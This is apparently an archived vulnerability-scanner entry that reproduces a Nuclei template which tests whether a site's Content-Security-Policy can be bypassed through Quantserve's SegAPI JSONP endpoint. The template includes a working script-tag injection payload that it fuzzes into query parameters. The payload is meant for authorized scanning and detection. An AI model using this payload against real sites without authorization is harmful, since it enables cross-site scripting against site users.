---
title: 'quantserve-segapi-csp-bypass: Content-Security-Policy Bypass - Quantserve SegAPI'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Quantserve SegAPI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/quantserve-segapi-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/wqCaKv3zym3LRvcqihu9m5K3wCuvHrLf_FfyXzvU85pL04DHyoazVQetZ5VXqNvoaVlKFKkSWyZZ8gSPV0XP-PNMlzSwdgf7KZqMAbT9k4I5x5aoHgVKhNLJn-nErQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-quantserve-segapi_28965
- https://s4e.io/tools/quantserve-pixel-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# quantserve-segapi-csp-bypass: Content-Security-Policy Bypass - Quantserve SegAPI

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wqCaKv3zym3LRvcqihu9m5K3wCuvHrLf_FfyXzvU85pL04DHyoazVQetZ5VXqNvoaVlKFKkSWyZZ8gSPV0XP-PNMlzSwdgf7KZqMAbT9k4I5x5aoHgVKhNLJn-nErQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Quantserve SegAPI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: quantserve-segapi-csp-bypass

info:
  name: Content-Security-Policy Bypass - Quantserve SegAPI
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,quantserve-segapi,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "quantserve.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: quantserve_segapi_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://segapi.quantserve.com/api/segments.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "quantserve_segapi_csp_xss == true"
# digest: 490a004630440220749aad32e73581622694dbcae76766b775ae7840a97b4c4cc5a1e733a2b6732202205a906d907780d1fe3f29bacab1c5bc8c522a2a43e0af1a2c2712bc2de113ce42:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_quantserve-segapi-csp-bypass-content-security-policy-bypass-quantserve-segapi.yaml`](../../pocs/2025/2025_quantserve-segapi-csp-bypass-content-security-policy-bypass-quantserve-segapi.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/quantserve-segapi-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-quantserve-segapi_28965
- https://s4e.io/tools/quantserve-pixel-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
